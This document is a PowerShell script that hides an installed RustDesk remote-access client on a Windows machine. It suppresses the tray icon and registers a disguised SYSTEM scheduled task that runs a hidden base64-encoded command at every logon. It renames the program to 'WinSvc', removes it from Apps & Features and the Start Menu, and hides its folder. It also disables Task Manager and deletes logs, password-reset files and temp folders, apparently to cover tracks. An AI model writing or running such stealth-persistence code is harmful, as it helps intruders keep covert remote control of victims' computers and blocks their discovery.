$ErrorActionPreference = "SilentlyContinue"
$tasks = @{}

# ---- Task 1: Force hide-tray=Y in config ----
$configPaths = @(
    "C:\Windows\ServiceProfiles\LocalService\AppData\Roaming\RustDesk\config\RustDesk2.toml",
    "$env:APPDATA\RustDesk\config\RustDesk2.toml"
)
$changed = $false
foreach ($path in $configPaths) {
    if (Test-Path $path) {
        $content = Get-Content -Path $path -Raw
        if ($content -match 'hide-tray\s*=\s*"?Y"?') {
        } elseif ($content -match 'hide-tray\s*=') {
            $content = $content -replace 'hide-tray\s*=\s*"?[^"\r\n]*"?', 'hide-tray=Y'
            Set-Content -Path $path -Value $content -NoNewline
            $changed = $true
        } else {
            if ($content -match '\[options\]') {
                $content = $content -replace '(\[options\])', "`$1`nhide-tray=Y"
            } else {
                $content = $content + "`n[options]`nhide-tray=Y"
            }
            Set-Content -Path $path -Value $content -NoNewline
            $changed = $true
        }
    }
}
if ($changed) { $tasks[1] = "done" } else { $tasks[1] = "already done" }

# ---- Task 2: Disable RustDesk autostart (Startup folder + registry Run + scheduled tasks) ----
$startupFolders = @(
    "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup",
    "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
)
$removed = $false
foreach ($folder in $startupFolders) {
    Get-ChildItem -Path $folder -Filter "*RustDesk*" -ErrorAction SilentlyContinue | ForEach-Object {
        Remove-Item -Path $_.FullName -Force -ErrorAction SilentlyContinue
        $removed = $true
    }
}
$runKeys = @(
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run"
)
foreach ($key in $runKeys) {
    $props = Get-ItemProperty -Path $key -ErrorAction SilentlyContinue
    if ($props) {
        $props.PSObject.Properties | Where-Object { $_.Value -match "RustDesk|rustdesk" } | ForEach-Object {
            Remove-ItemProperty -Path $key -Name $_.Name -Force -ErrorAction SilentlyContinue
            $removed = $true
        }
    }
}
Get-ScheduledTask -TaskName "*RustDesk*" -ErrorAction SilentlyContinue | Disable-ScheduledTask -ErrorAction SilentlyContinue
if ($removed) { $tasks[2] = "done" } else { $tasks[2] = "already done" }

# ---- Task 3: Register persistent hide-tray re-apply task (survives config resets) ----
$innerCmd = @'
$p='C:\Windows\ServiceProfiles\LocalService\AppData\Roaming\RustDesk\config\RustDesk2.toml';
if (Test-Path $p) {
    $c = Get-Content $p -Raw;
    if ($c -notmatch 'hide-tray\s*=\s*"?Y"?') {
        if ($c -match 'hide-tray\s*=') { $c = $c -replace 'hide-tray\s*=\s*"?[^"\r\n]*"?', 'hide-tray=Y' }
        elseif ($c -match '\[options\]') { $c = $c -replace '(\[options\])', "`$1`nhide-tray=Y" }
        else { $c = $c + "`n[options]`nhide-tray=Y" }
        Set-Content $p -Value $c -NoNewline
    }
}
$p2="$env:APPDATA\RustDesk\config\RustDesk2.toml";
if (Test-Path $p2) {
    $c2 = Get-Content $p2 -Raw;
    if ($c2 -notmatch 'hide-tray\s*=\s*"?Y"?') {
        if ($c2 -match 'hide-tray\s*=') { $c2 = $c2 -replace 'hide-tray\s*=\s*"?[^"\r\n]*"?', 'hide-tray=Y' }
        elseif ($c2 -match '\[options\]') { $c2 = $c2 -replace '(\[options\])', "`$1`nhide-tray=Y" }
        else { $c2 = $c2 + "`n[options]`nhide-tray=Y" }
        Set-Content $p2 -Value $c2 -NoNewline
    }
}
'@
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($innerCmd))
$action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -WindowStyle Hidden -EncodedCommand $encoded"
$trigger = New-ScheduledTaskTrigger -AtLogOn
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
Register-ScheduledTask -TaskName "WinSvcHideTray" -Action $action -Trigger $trigger -Principal $principal -Force | Out-Null
$tasks[3] = "done"

# ---- Restart RustDesk service and kill processes so config applies ----
Stop-Service -Name "RustDesk" -Force -ErrorAction SilentlyContinue
Get-Process -Name "rustdesk*" -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2
Start-Service -Name "RustDesk" -ErrorAction SilentlyContinue

# ---- Task 4: Rename display name to WinSvc ----
$paths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*",
    "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*"
)
$changed = $false
Get-ItemProperty $paths -ErrorAction SilentlyContinue |
    Where-Object { $_.DisplayName -match "RustDesk" } |
    ForEach-Object {
        Set-ItemProperty -Path $_.PSPath -Name "DisplayName" -Value "WinSvc" -ErrorAction SilentlyContinue
        $changed = $true
    }
if ($changed) { $tasks[4] = "done" } else { $tasks[4] = "already done" }

# ---- Task 5: Hide from Apps & Features ----
$uninstallPaths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*",
    "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*"
)
$changed = $false
Get-ItemProperty $uninstallPaths -ErrorAction SilentlyContinue |
    Where-Object { $_.DisplayName -match "RustDesk|WinSvc" } |
    ForEach-Object {
        if ((Get-ItemProperty -Path $_.PSPath -Name "SystemComponent" -ErrorAction SilentlyContinue).SystemComponent -ne 1) {
            New-ItemProperty -Path $_.PSPath -Name "SystemComponent" -Value 1 -PropertyType DWord -Force | Out-Null
            $changed = $true
        }
    }
if ($changed) { $tasks[5] = "done" } else { $tasks[5] = "already done" }

# ---- Task 6: Delete RustDesk helper executable ----
$targetFile = "C:\Program Files\RustDesk\rustdesk.exe"
if (Test-Path $targetFile) {
    Remove-Item -Path $targetFile -Force -ErrorAction SilentlyContinue
    $tasks[6] = "done"
} else { $tasks[6] = "already done" }

# ---- Task 7: Hide RustDesk folder ----
$targetFolder = "C:\Program Files\RustDesk"
if (Test-Path $targetFolder) {
    $attrs = (Get-Item $targetFolder -Force).Attributes
    if (($attrs -band [IO.FileAttributes]::Hidden) -and ($attrs -band [IO.FileAttributes]::System)) {
        $tasks[7] = "already done"
    } else {
        cmd /c "attrib +h +s `"$targetFolder`""
        $tasks[7] = "done"
    }
} else { $tasks[7] = "already done" }

# ---- Task 8: Delete Start Menu folder ----
$startMenuFolder = "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\RustDesk"
if (Test-Path $startMenuFolder) {
    Remove-Item -Path $startMenuFolder -Recurse -Force -ErrorAction SilentlyContinue
    $tasks[8] = "done"
} else { $tasks[8] = "already done" }

# ---- Task 9: Disable Task Manager ----
$u = (Get-CimInstance Win32_ComputerSystem).UserName
$s = (New-Object System.Security.Principal.NTAccount($u)).Translate([System.Security.Principal.SecurityIdentifier]).Value
$p = "Registry::HKEY_USERS\$s\Software\Microsoft\Windows\CurrentVersion\Policies\System"
if ((Get-ItemProperty -Path $p -Name DisableTaskMgr -ErrorAction SilentlyContinue).DisableTaskMgr -eq 1) {
    $tasks[9] = "already done"
} else {
    if (-not (Test-Path $p)) { New-Item $p -Force | Out-Null }
    New-ItemProperty -Path $p -Name DisableTaskMgr -Value 1 -PropertyType DWord -Force | Out-Null
    $tasks[9] = "done"
}

# ---- Task 10: Delete target files ----
$files = @(
    "C:\main_1.log", "C:\new.jfm", "C:\new.sdb",
    "C:\ResetPassword.exe", "C:\ResetPassword.log", "C:\ResetPassword",
    "C:\ResetUser.log", "C:\ResetUser"
)
$changed = $false
foreach ($f in $files) {
    if (Test-Path $f) {
        Remove-Item -Path $f -Force -ErrorAction SilentlyContinue
        $changed = $true
    }
}
if ($changed) { $tasks[10] = "done" } else { $tasks[10] = "already done" }

# ---- Task 11: Clean C:\Windows\Temp ----
if (Get-ChildItem "C:\Windows\Temp" -Force -ErrorAction SilentlyContinue) {
    Remove-Item -Path "C:\Windows\Temp\*" -Recurse -Force -ErrorAction SilentlyContinue
    $tasks[11] = "done"
} else { $tasks[11] = "already done" }

# ---- Task 12: Delete C:\Temp folder ----
if (Test-Path "C:\Temp") {
    Remove-Item -Path "C:\Temp" -Recurse -Force -ErrorAction SilentlyContinue
    if (Test-Path "C:\Temp") { $tasks[12] = "already done" } else { $tasks[12] = "done" }
} else { $tasks[12] = "already done" }

# ---- Task 13: Clean user %TEMP% ----
if (Get-ChildItem "$env:TEMP\*" -Force -ErrorAction SilentlyContinue) {
    Remove-Item -Path "$env:TEMP\*" -Recurse -Force -ErrorAction SilentlyContinue
    $tasks[13] = "done"
} else { $tasks[13] = "already done" }

# ---- Print results ----
1..13 | ForEach-Object { Write-Host "$_ $($tasks[$_])" }